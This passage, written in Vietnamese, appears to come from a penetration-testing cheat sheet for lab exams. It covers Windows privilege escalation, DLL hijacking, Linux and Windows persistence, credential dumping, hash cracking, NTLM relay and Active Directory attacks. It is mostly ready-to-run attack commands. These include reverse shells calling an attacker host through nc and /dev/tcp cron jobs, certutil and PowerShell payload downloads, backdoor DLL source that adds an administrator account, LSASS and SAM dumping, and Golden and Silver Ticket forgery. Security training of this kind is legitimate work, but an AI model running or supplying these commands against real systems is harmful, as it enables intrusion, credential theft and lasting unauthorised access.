msiexec /quiet /qn /i C:\temp\shell.msi   # install MSI → chạy payload với SYSTEM
```

**SAM file từ Backup:**
```powershell
# Windows tự backup SAM/SYSTEM vào đây — hay bị bỏ quên, không được xóa
dir C:\Windows\Repair
dir C:\Windows\System32\config\RegBack

# Download về Kali và decode hash
impacket-secretsdump -sam C:\Windows\Repair\SAM -system C:\Windows\Repair\SYSTEM LOCAL
```

**Weak Service Permissions:**
```powershell
# Tìm service binary mà user thường có thể ghi vào (writable binary)
# → thay binary = service restart = code chạy với quyền của service (thường SYSTEM)

# Cách 1: dùng AccessChk (upload lên target)
accesschk.exe -uwcqv "Everyone" * /accepteula   # service config writable
accesschk.exe -wvu "C:\Program Files" /accepteula   # binary writable

# Cách 2: PowerShell tìm service binary writable
Get-WmiObject win32_service | ForEach-Object {
    $path = $_.PathName -replace '"','' -replace ' .*',''
    if (Test-Path $path) {
        $acl = Get-Acl $path
        $acl.Access | Where {$_.IdentityReference -match "Everyone|Users|Authenticated" -and $_.FileSystemRights -match "Write|Full"} |
        Select @{n='Service';e={$_.ServiceName}},@{n='Path';e={$path}},FileSystemRights
    }
}

# Exploit: thay binary bằng reverse shell
copy C:\temp\shell.exe "C:\path\to\service.exe"
sc stop "ServiceName" && sc start "ServiceName"
# Hoặc restart máy: shutdown /r /t 0

# Stored Credentials — cmdkey lưu Windows credential
cmdkey /list   # hiện saved credentials
# Nếu có: "Target: TERMSRV/IP" = có saved RDP credential
# Dùng runas với /savecred để chạy với credential đó:
runas /savecred /user:Administrator "C:\temp\shell.exe"
```

**Scheduled Tasks — PrivEsc Vector:**
```powershell
# Enum tất cả scheduled tasks — tìm task chạy với SYSTEM mà binary writable
schtasks /query /fo LIST /v | findstr /i "task\|run as\|command\|status"

# PowerShell: tìm task chạy với SYSTEM
Get-ScheduledTask | Where { $_.Principal.RunLevel -eq 'Highest' } | Select TaskName,TaskPath

# Kiểm tra permission binary của task
# Nếu "Task To Run" = C:\path\script.bat → kiểm tra quyền ghi vào file đó!
icacls "C:\path\to\script.bat"
# → (M) = Modify, (F) = Full = có thể ghi

# Thay nội dung file script → khi task chạy = code của mình chạy với SYSTEM
echo 'net user backdoor P@ssw0rd /add && net localgroup administrators backdoor /add' > C:\path\script.bat

# Registry: check RunOnce, Run keys — cũng có thể writable
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
# Kiểm tra quyền ghi vào binary trong Run key
accesschk.exe -accepteula -wvu "C:\path\to\run_binary.exe"
```

**Token Impersonation:**
```powershell
# Nếu có SeImpersonatePrivilege: dùng các Potato attacks
# Kiểm tra:
whoami /priv | findstr /i "impersonate"

# GodPotato (Windows Server 2012+, Windows 8+) — chạy command với SYSTEM
.\GodPotato-NET4.exe -cmd "C:\temp\nc.exe KALI 4444 -e cmd.exe"

# PrintSpoofer (Windows 10/Server 2016/2019)
.\PrintSpoofer64.exe -c "C:\temp\nc.exe KALI 4444 -e cmd.exe"

# SweetPotato (tổng hợp nhiều kỹ thuật)
.\SweetPotato.exe -a "C:\temp\nc.exe KALI 4444 -e cmd.exe"

# Nếu có SeRestorePrivilege hoặc SeBackupPrivilege:
# → SAM dump qua Registry backup
reg save HKLM\SAM C:\temp\sam.hive /y
reg save HKLM\SYSTEM C:\temp\sys.hive /y
# Download → impacket-secretsdump
```

**Upload tools lên Windows:**
```powershell
# certutil: tool Windows dùng để handle certificate, cũng download được file
certutil -urlcache -split -f http://KALI/tool.exe C:\temp\tool.exe

# PowerShell Invoke-WebRequest: tương đương wget/curl
powershell -c "iwr http://KALI/tool.exe -OutFile C:\temp\tool.exe"

# SMB share: dùng khi HTTP bị block bởi firewall
# Kali serve thư mục hiện tại qua SMB:
impacket-smbserver share . -smb2support
# Target copy file về:
copy \\KALI_IP\share\tool.exe C:\temp\
```

---

## 💻 DLL HIJACKING

> Service tìm DLL theo thứ tự thư mục. Nếu thư mục đầu tiên writable → đặt DLL giả vào đó → khi service load DLL → code trong DLL chạy với quyền của service.

```bash
# Tìm DLL bị hijack bằng Procmon trên Windows:
# Filter: Process = service.exe AND Result = NAME NOT FOUND AND Path ends .dll
# → ghi lại path service tìm nhưng không thấy → đặt DLL giả vào đó

# Xem service chạy với quyền user nào — SYSTEM = payload chạy với SYSTEM
Get-CimInstance Win32_Service | select Name,PathName,StartName

# DLLs hay bị hijack (không tồn tại mặc định, service tìm trong folder writable):
# IKEEXT service → wlbsctrl.dll
# AppMgmt → APMon.dll
# Nhiều app → TextShaping.dll
```

```c
// dll_backdoor.c
// DllMain là entry point, chạy ngay khi service load DLL này
// DLL_PROCESS_ATTACH = event "DLL vừa được load" → code trong đây chạy ngay
#include <stdlib.h>
#include <windows.h>
BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
        system("cmd /c net user backdoor P@ssw0rd /add");
        system("cmd /c net localgroup administrators backdoor /add");
        // Hoặc reverse shell:
        // system("cmd /c C:\\temp\\nc.exe KALI 4444 -e cmd.exe");
    }
    return TRUE;
}
```

```bash
# Compile DLL trên Kali nhắm target Windows x64
# x86_64-w64-mingw32-gcc là cross-compiler, chạy trên Linux nhưng ra file Windows
x86_64-w64-mingw32-gcc -shared -o TextShaping.dll dll_backdoor.c -lws2_32

# 32-bit (kiểm tra service là 32 hay 64 bit trước)
i686-w64-mingw32-gcc -shared -o TextShaping.dll dll_backdoor.c -lws2_32

# Upload DLL vào folder → restart service để trigger
sc stop "ServiceName" && sc start "ServiceName"
```

---

## 🐧 LINUX BACKDOOR & PERSISTENCE

> Sau khi leo root: dựng backdoor để giữ access phòng mất shell. SSH key là cách ổn định nhất.

```bash
# ─── SSH key backdoor (cách tốt nhất) ───
# Thêm public key của Kali vào root → SSH vào bất cứ lúc nào không cần password
mkdir -p /root/.ssh && chmod 700 /root/.ssh
echo "$(cat ~/.ssh/id_rsa.pub)" >> /root/.ssh/authorized_keys
# Lệnh trên chạy trên Kali — dùng $() để tự điền nội dung public key vào
# Nhưng thường chạy trên TARGET → phải paste thủ công nội dung key:
echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
# Kali vào: ssh -i ~/.ssh/id_rsa root@IP

# ─── Tạo user backdoor (không dùng root để ít bị nghi hơn) ───
useradd -m -s /bin/bash backdoor          # tạo user mới có home directory
echo "backdoor:P@ssw0rd" | chpasswd       # đặt password
usermod -aG sudo backdoor                 # thêm vào group sudo (Ubuntu/Debian)
usermod -aG wheel backdoor                # thêm vào group wheel (CentOS/RHEL)

# ─── SUID bash (leo lại root nhanh nếu cần) ───
# Copy bash và set SUID → user thường có thể gọi bash -p để chạy với quyền root
cp /bin/bash /tmp/.hidden_bash
chmod +s /tmp/.hidden_bash
# Dùng: /tmp/.hidden_bash -p → euid=root!

# ─── Cron job reverse shell (tự động reconnect về Kali) ───
# Thêm cron entry chạy mỗi phút: nếu mất shell → 1 phút sau tự bắn lại
echo "* * * * * root bash -i >& /dev/tcp/KALI_IP/4444 0>&1" >> /etc/crontab
# Kali luôn chạy listener để nhận: rlwrap nc -lvnp 4444

# ─── Writable /etc/passwd (thêm root user mới) ───
# Tạo hash password:
openssl passwd -1 -salt x P@ssw0rd
# Thêm user mới với UID 0 (root) vào /etc/passwd:
echo 'backdoor:$1$x$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su backdoor   # → root shell
```

---

## 🚪 WINDOWS BACKDOOR & PERSISTENCE

> Sau khi leo được SYSTEM/Admin, dựng backdoor để giữ access phòng mất shell.

```powershell
# Tạo user mới và thêm vào Administrators
net user backdoor P@ssw0rd /add
net localgroup administrators backdoor /add

# Enable RDP: tắt registry chặn RDP, mở firewall
# → sau đó kết nối bằng xfreerdp hoặc RDP client
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes

# Enable WinRM: cho phép PowerShell remoting từ xa
# → sau đó dùng evil-winrm để vào
Enable-PSRemoting -Force -SkipNetworkProfileCheck
winrm set winrm/config/service '@{AllowUnencrypted="true"}'

# Scheduled Task: tự chạy reverse shell mỗi lần có user đăng nhập
schtasks /create /sc onlogon /tn "WindowsUpdate" /tr "C:\temp\nc.exe KALI 4444 -e cmd.exe" /ru SYSTEM /f

# Registry RunKey: tự chạy khi user đăng nhập (không cần admin, HKCU là của user)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Update /t REG_SZ /d "C:\temp\nc.exe KALI 4444 -e cmd.exe" /f
```

---

## 🔑 DUMP CREDENTIALS & REUSE CHAIN

> Sau khi leo root/SYSTEM: dump tất cả creds → thử lên các máy khác (credential reuse chain).

**Dump Windows:**
```powershell
# Mimikatz: tool đọc credential từ LSASS memory (tiến trình quản lý authentication)
privilege::debug                        # cần quyền debug để đọc LSASS
sekurlsa::logonpasswords                # dump cleartext password và NTLM hash của session đang đăng nhập
lsadump::sam                            # dump NTLM hash của tất cả local account từ SAM database
lsadump::dcsync /domain:CORP.LOCAL /all /csv  # giả vờ là DC để request sync → dump hash toàn domain!

# LSASS dump KHÔNG cần Mimikatz (AV thường detect Mimikatz):

# Method 1: Task Manager dump (GUI)
# → Task Manager → Details → lsass.exe → Create dump file
# Download file .dmp về Kali → Mimikatz offline

# Method 2: comsvcs.dll (Windows built-in, ít bị AV detect)
# Tìm PID của lsass trước
Get-Process lsass | Select Id
# Dump (phải chạy với SYSTEM hoặc admin):
rundll32 C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\temp\lsass.dmp full
# Download về Kali → đọc bằng:
impacket-secretsdump -system system.hive -sam sam.hive -security security.hive LOCAL

# Method 3: ProcDump (Sysinternals — ít bị flag hơn)
.\procdump.exe -accepteula -ma lsass.exe C:\temp\lsass.dmp
# Trên Kali:
pypykatz lsa minidump lsass.dmp    # pip install pypykatz

# Dump SAM và SYSTEM về Kali rồi decode — không cần Mimikatz
# SAM chứa hash nhưng bị mã hoá bởi key trong SYSTEM
reg save HKLM\SAM C:\temp\sam.hive
reg save HKLM\SYSTEM C:\temp\system.hive
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# Dump qua network từ Kali (nếu đã có admin creds)
impacket-secretsdump DOMAIN/Administrator:pass@IP
impacket-secretsdump -hashes :NTLM_HASH DOMAIN/Administrator@IP
```

**Dump Linux:**
```bash
# Tìm password bị hard-code trong code, config file, .env
grep -r "password" /etc /home /var/www 2>/dev/null | grep -v "Binary\|#"
find / -name "*.conf" -o -name "*.php" -o -name ".env" 2>/dev/null | xargs grep -l "pass" 2>/dev/null

# History: dev hay gõ nhầm password vào command line, bị lưu trong history
cat ~/.bash_history | grep -i "pass\|ssh\|mysql\|ftp"

# Windows: PuTTY lưu SSH session → hay có hostname và username nội bộ
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
```

**Spray creds — thử credentials lên các máy khác:**
```bash
# Spray một creds lên toàn bộ subnet — tìm máy nào dùng cùng password
# --continue-on-success: không dừng khi tìm thấy, test hết tất cả
netexec smb   192.168.1.0/24 -u Administrator -p Password123 --continue-on-success
netexec smb   192.168.1.0/24 -u Administrator -H NTLM_HASH   --continue-on-success
netexec winrm 192.168.1.0/24 -u user -p pass  --continue-on-success
netexec ssh   192.168.1.0/24 -u user -p pass  --continue-on-success
# [+] (Pwn3d!) = đăng nhập được với quyền admin → vào ngay!

# Vào từng máy bằng creds dump được
evil-winrm -i IP -u Administrator -H NTLM_HASH
impacket-psexec Administrator@IP -hashes :NTLM_HASH
impacket-wmiexec Administrator@IP -hashes :NTLM_HASH
```

**Brute Force — Lỗi file format hay gặp:**
```bash
# Wordlist Windows (CRLF line ending \r\n) → hydra/hashcat crack fail!
# Vì tool xem "password\r" ≠ "password" → không match dù đúng

cat -A wordlist.txt | head    # thấy ^M ở cuối mỗi dòng = Windows line ending
dos2unix wordlist.txt          # convert \r\n → \n là xong
sed -i 's/\r//' wordlist.txt   # alternative nếu không có dos2unix

# Tạo wordlist từ content website target (tên sản phẩm, khẩu hiệu, từ chuyên ngành)
# Người dùng hay đặt password liên quan đến công ty
cewl http://IP -d 2 -m 5 > cewl_words.txt

# Thêm biến thể: Password1, password!, P@ssword, PASSWORD...
hashcat --stdout cewl_words.txt -r /usr/share/hashcat/rules/best64.rule > combined.txt
```

---

## 🔑 BẺ KHÓA FILE MẬT KHẨU (Password File Cracking)

> **Nguyên tắc:** Phần mềm lưu trữ secret có định dạng file cố định. Phải extract hash đúng định dạng trước khi crack.
> **Quan trọng:** Sửa đúng định dạng hash trước khi crack! Crack sai format = không bao giờ ra kết quả dù đúng wordlist.

### KeePass (.kdbx)

```bash
# Tìm file KeePass
find / -name "*.kdbx" 2>/dev/null

# Extract hash → crack
keepass2john database.kdbx > keepass.hash
cat keepass.hash    # kiểm tra format: database:$keepass$2*...

john --wordlist=rockyou.txt keepass.hash
hashcat -m 13400 keepass.hash rockyou.txt

# Sau khi có master password → mở file bằng
keepassxc database.kdbx    # GUI, hoặc:
keepassxc-cli show database.kdbx -k -a Password "Entry Name"   # CLI
# → xem tất cả entries: keepassxc-cli ls database.kdbx
```

### ZIP / Archive bảo vệ bằng password

```bash
# ZIP
zip2john protected.zip > zip.hash
john --wordlist=rockyou.txt zip.hash

# RAR
rar2john protected.rar > rar.hash
john --wordlist=rockyou.txt rar.hash

# 7zip
7z2john protected.7z > 7z.hash
john --wordlist=rockyou.txt 7z.hash

# ⚠️ Lưu ý: zip2john output có định dạng "file.zip/inner_file:$zip2$..."
# hashcat dùng: hashcat -m 13600 zip.hash rockyou.txt (zip), -m 23700 (zip2)
```

### SSH Private Key

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=rockyou.txt id_rsa.hash
```

### DevOps / Automation Secrets — Các định dạng hay gặp

```bash
# ══ Ansible Vault ══
# File bắt đầu bằng $ANSIBLE_VAULT;1.1;AES256
cat playbook.yml | grep -A5 "vault"
find / -name "*.vault" -o -name "vault.yml" 2>/dev/null

ansible2john vault_file > vault.hash
john --wordlist=rockyou.txt vault.hash
# hashcat -m 16900 vault.hash rockyou.txt

# Sau khi có password:
ansible-vault decrypt vault_file --ask-vault-pass
ansible-vault view secret.yml --vault-password-file vault_pass.txt

# ══ .env file (Laravel, Django, Node.js) ══
find / -name ".env" 2>/dev/null
cat .env    # thường có: DB_PASS, APP_KEY, AWS_SECRET, API_KEY

# ══ Docker / Kubernetes secrets ══
cat ~/.docker/config.json    # Docker registry creds (base64 encoded!)
echo "BASE64_STRING" | base64 -d    # decode để lấy user:pass

kubectl get secrets -n default
kubectl get secret SECRET_NAME -o jsonpath='{.data.password}' | base64 -d

# ══ Jenkins / CI-CD ══
find / -name "credentials.xml" 2>/dev/null    # Jenkins encrypted creds
cat /var/lib/jenkins/secrets/master.key
# Sau đó dùng jenkins-decrypt tool

# ══ Config files hay chứa creds ══
find / -name "*.conf" -o -name "*.config" -o -name "*.yml" 2>/dev/null | \
  xargs grep -l "password\|secret\|token\|key" 2>/dev/null
grep -ri "password" /etc/ /home/ /var/www/ /opt/ 2>/dev/null | grep -v "Binary"
```

### QUAN TRỌNG: Đừng crack /etc/shadow trong lab!

```bash
# /etc/shadow chứa sha512crypt ($6$...) → hashcat -m 1800
# Nhưng: crack SHA512 với rockyou.txt mất RẤT NHIỀU THỜI GIAN (hàng giờ)
# → Trong lab, NẾU có /etc/shadow, hãy ưu tiên:
#   1. Tìm cách leo quyền khác (sudo, SUID, capabilities...)
#   2. Tìm cleartext password trong config files
#   3. CHỈ crack shadow nếu không còn cách nào khác và còn thừa thời gian

# Nếu bắt buộc crack shadow:
unshadow /etc/passwd /etc/shadow > combined.txt
hashcat -m 1800 combined.txt rockyou.txt    # sha512crypt — CHẬM!
# Hoặc john --wordlist=rockyou.txt combined.txt
```

### Non-Default Ports — Luôn Hỏi "Service Gì Đây?"

```bash
# Nmap hay phát hiện port lạ: 8888, 9000, 9090, 10000, 27017...
# → Đừng bỏ qua! Luôn hỏi: service nào đang chạy ở port này?

nmap -sV -p PORT IP    # -sV để detect service + version

# Telnet/nc thử "banner grabbing"
nc IP PORT
telnet IP PORT

# Nếu HTTP-based: truy cập bằng browser / curl
curl http://IP:PORT
curl -k https://IP:PORT

# Dùng shodan-style fingerprinting nếu không biết:
nmap -sV --version-intensity 9 -p PORT IP

# Port lạ hay là:
# 8080, 8443 = web server ẩn (Tomcat, Jenkins, Grafana, Kibana...)
# 8888 = Jupyter Notebook (no-auth = RCE ngay!)
# 9200 = Elasticsearch (no-auth = dump all data)
# 27017 = MongoDB (no-auth = full access)
# 6379 = Redis (no-auth = write SSH key)
# 5000 = Flask dev server (debug mode = RCE!)
# 2375, 2376 = Docker API (exposed = host root!)
# 4848 = GlassFish admin
# 9090 = Cockpit (Linux web admin)
# 10000 = Webmin (default admin panel)
```

---

## 📡 RESPONDER + NTLM RELAY

> **Responder**: giả lập các service (LLMNR/NBT-NS/MDNS) để bắt NTLMv2 hash khi máy Windows broadcast tên máy không tìm được.
> **NTLMRelayx**: relay hash sang máy khác không có SMB Signing → code execution.

```bash
# ─── BƯỚC 1: Kiểm tra SMB Signing ───
# Máy không có SMB Signing = có thể relay (không cần crack hash)
netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt
# → relay_targets.txt chứa IP không có SMB Signing

# ─── CÁC 2: Tắt SMB và HTTP trong Responder (để NTLMRelayx dùng) ───
# Nếu relay: Responder chỉ dùng để bắt broadcast, NTLMRelayx làm relay
# Sửa /etc/responder/Responder.conf:
sed -i 's/SMB = On/SMB = Off/' /etc/responder/Responder.conf
sed -i 's/HTTP = On/HTTP = Off/' /etc/responder/Responder.conf

# ─── BƯỚC 2a: Chỉ BẮT hash (khi không relay được) ───
# Responder lắng nghe, tắt SMB/HTTP để không conflict
# KHÔI PHỤC SMB/HTTP = On nếu chỉ bắt hash:
sudo responder -I tun0 -wrf
# Chờ máy Windows trong mạng broadcast → bắt NTLMv2 hash

# Crack hash bắt được
hashcat -m 5600 ntlmv2_hash.txt rockyou.txt   # NTLMv2

# ─── BƯỚC 2b: RELAY sang target ───
# Terminal 1: NTLMRelayx relay đến danh sách target
impacket-ntlmrelayx -tf relay_targets.txt -smb2support
# → tự execute SAM dump khi relay thành công!

# Relay với command execution
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "net user backdoor P@ssw0rd /add && net localgroup administrators backdoor /add"

# Terminal 2: Responder bắt broadcast (SMB/HTTP = Off)
sudo responder -I tun0

# Trigger thủ công: gửi UNC path → Windows cố kết nối → bắt hash
# Nếu có RCE trên máy khác trong mạng:
# [TARGET] net use \\KALI_IP\share
# [TARGET] dir \\KALI_IP\share

# ─── BƯỚC 3: Dùng hash đã relay (secrets dump) ───
impacket-secretsdump -sam /path/from/relay -system /path/from/relay LOCAL
# NTLMRelayx tự dump SAM → đọc local hashes → spray tiếp
```

---

## 🏰 ACTIVE DIRECTORY

> AD là hệ thống quản lý user/máy tính trong doanh nghiệp. Mục tiêu cuối: **Domain Admin**. BloodHound vẽ đường đi ngắn nhất.

```bash
# ═══ BƯỚC 1: Thu thập data AD (BloodHound) ═══
# Chạy: [KALI]
bloodhound-python -u user -p pass -ns DC_IP -d corp.local -c All
# [*] Found AD domain: corp.local
# [*] Connecting to LDAP server: dc01.corp.local
# [*] Found 1 domains
# [*] Found 15 computers
# [*] Found 42 users
# [*] Done in 00M 15S
# Output: 20231210_corp_local_users.json, computers.json, groups.json...

# ═══ BƯỚC 2: Import vào BloodHound GUI ═══
# Chạy: [KALI]
sudo neo4j start                      # khởi động database (port 7474)
bloodhound &                          # mở GUI
# → Login: neo4j / neo4j (đổi pass lần đầu)
# → Upload Data → kéo tất cả file .json vào
# → Pre-Built Queries → "Shortest Paths to Domain Admins" ← BẮT ĐẦU ĐÂY

# ═══ BƯỚC 3: Đọc kết quả → chọn attack path ═══
# Scenario 1: john --[MemberOf]--> IT Support --[AdminTo]--> WEB01
#   → compromise john → shell trên WEB01 → collect hashes

# Scenario 2: svc_backup --[GenericWrite]--> jsmith --[MemberOf]--> Domain Admins
#   → Force reset password jsmith → đăng nhập DC!

# ═══ BƯỚC 4: Mark owned sau mỗi compromise ═══
# Click phải vào node trong BloodHound → "Mark as Owned"
# Rồi chạy: Pre-Built Queries → "Shortest Path from Owned Principals"
# → BloodHound tính lại đường đi từ những gì đã có

# ═══ BloodHound Cypher Queries hữu dụng ═══
# (Dán vào Raw Query box trong GUI):
# Tìm tất cả path từ domain user thường → Domain Admin
MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"})) RETURN p

# Tìm tất cả user có thể Kerberoast (có SPN)
MATCH (u:User) WHERE u.hasspn=true RETURN u.name, u.serviceprincipalnames

# Tìm AS-REP roastable accounts
MATCH (u:User) WHERE u.dontreqpreauth=true RETURN u.name

# Tìm user có admin rights trên máy nào đó (lateral movement)
MATCH (u:User)-[:AdminTo]->(c:Computer) RETURN u.name, c.name

# Tìm path qua kerberoastable user
MATCH p=shortestPath((n:Group {name:"DOMAIN USERS@CORP.LOCAL"})-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"})) RETURN p

# Mark node là "owned" sau khi compromise (click phải → Mark as Owned trong GUI)
# Rồi chạy: Pre-Built Queries → "Shortest Path from Owned Principals"

# NetExec: enum nhanh users, groups, password policy
# Password policy quan trọng: lockout threshold trước khi spray!
netexec smb DC_IP -u user -p pass --shares --users --groups --pass-pol

ldapsearch -x -H ldap://DC_IP -b "dc=corp,dc=local" -D "user@corp.local" -w pass
windapsearch -d corp.local --dc DC_IP -u "" --users --privileged-users
```

**Kerberoasting:**
```bash
# Chạy: [KALI]
# BƯỚC 1: Request TGS ticket của service account
impacket-GetUserSPNs corp.local/user:pass -dc-ip DC_IP -request -outputfile kerb.txt
# ServicePrincipalName         Name        MemberOf           PasswordLastSet
# ---------------------------  ----------  -----------------  -------------------
# MSSQLSvc/db01.corp.local     svc_mssql   DOMAIN USERS       2024-01-10 09:00:00
# HTTP/web01.corp.local        svc_web                        2023-06-15 08:30:00
# → kerb.txt chứa: $krb5tgs$23$*svc_mssql*CORP.LOCAL*...

# BƯỚC 2: Crack hash
hashcat -m 13100 kerb.txt rockyou.txt
# $krb5tgs$23$*svc_mssql...: Mssql@2024!     ← CRACK ĐƯỢC!

# BƯỚC 3 — TIẾP THEO sau khi crack:
# Nếu svc_mssql là domain user thường:
netexec smb DC_IP -u svc_mssql -p 'Mssql@2024!' --shares  # check quyền
evil-winrm -i IP -u svc_mssql -p 'Mssql@2024!'           # nếu có WinRM

# Nếu svc_mssql có quyền cao hơn (BloodHound kiểm tra):
# MemberOf Domain Admins? → đăng nhập DC ngay
# GenericAll trên user? → reset password user đó
# AdminTo computer? → psexec vào máy đó
```

**AS-REP Roasting:**
```bash
# Chạy: [KALI]
# BƯỚC 1: Request AS-REP (không cần password vì pre-auth bị tắt)
impacket-GetNPUsers corp.local/ -dc-ip DC_IP -usersfile users.txt \
  -format hashcat -outputfile asrep.txt
# $krb5asrep$23$john@CORP.LOCAL:...   ← tìm thấy!

# BƯỚC 2: Crack
hashcat -m 18200 asrep.txt rockyou.txt
# john@CORP.LOCAL: Password123   ← crack được!

# BƯỚC 3 — TIẾP THEO: dùng như domain user bình thường
netexec smb DC_IP -u john -p 'Password123' --users  # enum thêm
evil-winrm -i IP -u john -p 'Password123'           # WinRM nếu có
# → Check BloodHound xem john có path lên Domain Admin không
```

**Pass-the-Hash / Pass-the-Ticket:**
```bash
# Pass-the-Hash: Windows authentication có thể dùng hash NTLM thay password
# → không cần crack → dùng thẳng hash dump được
evil-winrm -i IP -u Administrator -H NTLM_HASH
impacket-psexec Administrator@IP -hashes :NTLM_HASH
xfreerdp /u:Administrator /pth:NTLM_HASH /v:IP /cert-ignore

# Pass-the-Ticket: dùng Kerberos ticket thay username/password
impacket-getTGT corp.local/user:pass -dc-ip DC_IP   # lấy ticket .ccache
export KRB5CCNAME=user.ccache                        # set ticket vào env
impacket-psexec -k -no-pass corp.local/user@TARGET  # dùng ticket để vào
```

**ACL Abuse:**
```bash
# BloodHound tìm ra: "john có GenericAll trên Domain Admins"
# → john có thể thêm bất kỳ ai vào Domain Admins!
net rpc group addmem "Domain Admins" john -U "CORP/john%Password" -S DC_IP

# WriteDACL trên domain object → thêm DCSync permission → dump tất cả hash
Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity john -Rights DCSync
impacket-secretsdump corp.local/john:pass@DC_IP

# ForceChangePassword: đổi password user mà không cần biết password cũ
net rpc password TARGET_USER "NewP@ss123!" -U "CORP/attacker%AttackerPass" -S DC_IP

# GenericWrite trên user: thêm SPN giả để Kerberoast
# Targeted Kerberoasting: tạo SPN trên user có GenericWrite → request TGS → crack
Set-DomainObject -Identity TARGET_USER -Set @{serviceprincipalname='fake/spn'} -Verbose
impacket-GetUserSPNs corp.local/attacker:pass -dc-ip DC_IP -request
```

**Silver Ticket:**
```bash
# Silver Ticket: forge TGS cho service cụ thể bằng hash của service account
# → truy cập service mà không cần KDC (domain controller) biết
# Cần: service account NTLM hash, Domain SID, SPN của service

# Lấy Domain SID
impacket-lookupsid corp.local/user:pass@DC_IP | grep "Domain SID"

# Forge silver ticket (ví dụ: truy cập SMB của TARGET)
impacket-ticketer -nthash SERVICE_NTLM_HASH \
  -domain-sid S-1-5-21-XXXX-XXXX-XXXX \
  -domain corp.local \
  -spn cifs/TARGET.corp.local \
  Administrator

export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@TARGET.corp.local
```

**Golden Ticket:**
```bash
# Golden Ticket: forge TGT bằng krbtgt hash → truy cập bất kỳ service nào trong domain
# Cần: krbtgt NTLM hash (từ DCSync), Domain SID

# Dump krbtgt hash từ DC
impacket-secretsdump corp.local/Administrator:pass@DC_IP | grep krbtgt

# Forge golden ticket
impacket-ticketer -nthash KRBTGT_HASH \
  -domain-sid S-1-5-21-XXXX-XXXX-XXXX \
  -domain corp.local \
  Administrator   # username bất kỳ, kể cả không tồn tại

export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@DC_IP

# Mimikatz golden ticket
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:HASH /ptt
```

**AD CS — Certipy (ESC1-ESC8):**
> Active Directory Certificate Services. **ESC1** là lỗi phổ biến nhất: template cho phép bất kỳ user nào request cert với SAN tùy ý → request cert với UPN của Domain Admin → authenticate → dump hash.

```bash
# [KALI] pip install certipy-ad

# Bước 1: Tìm template dễ bị tấn công
certipy find -u user@corp.local -p pass -dc-ip DC_IP -vulnerable -stdout
# → tìm template có: ESC1, ENROLLEE_SUPPLIES_SUBJECT, Client Authentication

# Bước 2: ESC1 — request cert với subjectAltName của Domain Admin
certipy req -u user@corp.local -p pass \
  -ca CORP-CA \
  -template VulnerableTemplate \
  -upn administrator@corp.local \
  -dc-ip DC_IP
# → tạo administrator.pfx

# Bước 3: Dùng cert để lấy TGT và NTLM hash của Administrator
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → in ra: NT hash của administrator → dùng Pass-the-Hash ngay!

# ESC8 — NTLM Relay đến AD CS HTTP endpoint
# Cần relay target là DC (máy không có SMB Signing)
impacket-ntlmrelayx -t http://CA_SERVER/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController
sudo responder -I tun0
# → khi DC broadcast LLMNR → relay → lấy cert của DC → dump DC hash

# ESC4 — template bị cấu hình sai (WritePKIEnrollmentFlag)
certipy template -u user@corp.local -p pass \
  -template VulnerableTemplate \
  -save-old
certipy req -u user@corp.local -p pass \
  -ca CORP-CA -template VulnerableTemplate \
  -upn administrator@corp.local
```

**Delegation Attacks:**
```bash
# Unconstrained Delegation: máy có thể impersonate BẤT KỲ user nào
# Tìm máy có unconstrained delegation (trừ DC — DC luôn có)
Get-ADComputer -Filter {TrustedForDelegation -eq $True} -Properties TrustedForDelegation

# Constrained Delegation: service có thể impersonate user đến các service cụ thể
Get-ADUser -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo
Get-ADComputer -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo

# Khai thác Constrained Delegation (có NTLM hash của service account)
impacket-getST -spn cifs/TARGET.corp.local \
  corp.local/svcaccount \
  -hashes :SERVICE_NTLM_HASH \
  -impersonate Administrator \
  -dc-ip DC_IP
export KRB5CCNAME=Administrator@cifs_TARGET.ccache
impacket-psexec -k -no-pass corp.local/Administrator@TARGET.corp.local
```

**LAPS:**
```bash
# LAPS (Local Administrator Password Solution): DC quản lý password local admin mỗi máy
# Nếu user có quyền đọc LAPS → đọc được cleartext password local admin!

# Kiểm tra máy nào đang dùng LAPS (ms-mcs-AdmPwdExpirationTime tồn tại)
ldapsearch -x -H ldap://DC_IP -b "dc=corp,dc=local" \
  -D "user@corp.local" -w pass \
  "(ms-mcs-AdmPwdExpirationTime=*)" ms-mcs-AdmPwd ms-mcs-AdmPwdExpirationTime

# Đọc LAPS password (nếu có quyền)
Get-ADComputer -Filter * -Properties ms-mcs-AdmPwd | Select Name,ms-mcs-AdmPwd
netexec ldap DC_IP -u user -p pass --module laps
```

---

## 🔀 PIVOTING — ĐI QUA NHIỀU LỚP MẠNG

> **Vấn đề:** Kali không reach được vùng nội bộ trực tiếp.
